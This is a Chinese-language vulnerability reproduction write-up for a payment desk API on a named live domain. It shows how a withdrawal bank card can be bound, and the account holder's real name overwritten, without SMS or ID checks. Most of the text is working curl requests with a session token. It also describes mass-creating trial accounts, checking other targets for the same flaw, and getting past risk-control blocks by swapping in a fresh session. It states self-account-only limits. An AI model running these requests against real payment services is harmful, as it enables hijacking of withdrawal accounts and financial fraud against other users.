# P88 h5desk 出金收款卡零验证绑定（createBankAccount）

## 前置条件
1. 一个 P88 / A02 试用号（注册通道零短信，历史上可批量造，如 `a02gt1026744` / 自设密码）。
2. 由 galaxy 网关 `/_glaxy_xxxx_/deposit/queryDepositCounter` 零短信签发的 desk 会话 `s0`
   （该值会作为 `s0=` 参数拼进官方 payUrl，属易泄露会话凭据）。
3. 只对自建号操作；绑卡会真实写库，勿对他人账户使用。

## 接口契约
- 域：`https://pay.pay978.com`，前缀 `/hulk/xray/desk/`
- 会话：无 Cookie，凭 body/query 里的 `s0`
- 返回：`{"head":{"code":"0000","message":...},"body":...}`

## 复现步骤

### 0) 基线（确认 s0 有效 + 账户现状）
```bash
curl -s -X POST 'https://pay.pay978.com/hulk/xray/desk/user/getProductUserTotal' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 's0=<S0>&loginName=<loginName>'
# → {"head":{"code":"0000"},"body":{"productId":"A02","drawCoinInfo":{
#      "usableAmount":0,"usableCnyAmount":0.00,"isRecharge":0,"isWithdraw":0,
#      "isSale":0,"isKycUser":0,"realName":"","phoneNumber":""}}}
# 记录绑卡前的 realName / isWithdraw / isKycUser 作为对照
```

### 1) 绑卡（无短信、无证件、无持卡人校验）
```bash
curl -s -X POST 'https://pay.pay978.com/hulk/xray/desk/user/createBankAccount' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data '{
    "s0":"<S0>",
    "loginName":"<loginName>",
    "transferType":1,
    "deviceId":"<32位hex>",
    "domainName":"<业务前端域名>",
    "terminalType":"MOB",
    "bankAccountList":[{
      "cardType":"借记卡",
      "bankCode":"ICBC",
      "bankName":"工商银行",
      "accountName":"<自拟持卡人姓名>",
      "accountNo":"6217000000000000",
      "province":"湖南",
      "city":"长沙",
      "address":"",
      "branchName":"测试支行"
    }]
  }'
# → HTTP 200 {"head":{"code":"0000","message":"账号添加成功","fieldErrs":null},"body":null}
```
判据：`code=0000` + `message=账号添加成功`；请求里 **没有** code/smsCode/idCard/verifyType 之类字段也能成功 —— 即缺第二因子的直接证据。

### 2) 回读（证明服务端持久化 + realName 被覆盖）
```bash
curl -s -X POST 'https://pay.pay978.com/hulk/xray/desk/user/queryBankAccount' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 's0=<S0>&loginName=<loginName>&transferType=1'
# → {"head":{"code":"0000"},"body":{
#      "productId":"A02","loginName":"<loginName>",
#      "realName":"<自拟持卡人姓名>",          ← 原为 null/空，被请求值回写
#      "bankAccountList":[{"id":1531429,"accountNo":"0000",
#        "accountName":"<自拟持卡人姓名>","bankName":"工商银行",
#        "bankCode":"ICBC","cardType":"借记卡"}]}}
```
判据：`bankAccountList` 出现新卡（含服务端自增 `id`）且 `body.realName` 等于步骤 1 的自拟姓名
→ 姓名是服务端持久化写入，不是前端展示。

### 3) 影响边界复核
```bash
# 再查一次，确认绑卡未产生余额/未解锁出金权限
curl -s -X POST 'https://pay.pay978.com/hulk/xray/desk/user/getProductUserTotal' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 's0=<S0>&loginName=<loginName>'
# → usableAmount=0, isWithdraw=0, isSale=0, isKycUser=0（与基线一致）
```

## 结论与影响
- 成立点：出金收款账户绑定的**第二因子完全缺失**（无短信、无证件、无持卡人一致性校验），且持卡人姓名可回写覆盖账户 `realName`。
- 未成立点：本次自建号余额为 0、`isWithdraw=0`，无法据此实际发起卖币/提现，**未验证资金到账**；
  影响按「出金账户劫持的前置条件（会话泄露即改收款卡）」计，不写成资金盗取成功。
- 放大面：`s0` 以 query 参数出现在官方 payUrl 中，易经浏览器历史、Referer、日志、截图泄露。

## 同类目标速判
1. 找 `/hulk/xray/desk/user/createBankAccount` 或同族 `createBankAccount/createPayee/addBankCard`；
2. 请求体里尝试**不带** `smsCode`/`verifyCode`/`idCard`，看是否仍 `code=0000`；
3. 立刻 `queryBankAccount` 回读，看 `bankAccountList` 是否真的多了一条 + 账户姓名是否被改。

## 失败时的常见原因
- `head.code` 非 0000：多半是 s0 过期（重新走 gateway 签发）或 `loginName` 与 s0 不匹配；
- 返回 403/风控：s0 已被判定异常，换新签发的 s0；
- 绑卡成功但 queryBankAccount 读不到：注意 `transferType` 必须与绑卡时一致（1=银行卡）；
- 想让结果更"实"但别越界：只能用自己的号，向自建号充值再出金才可能验证到账，不要用他人账户与真实资金链路。
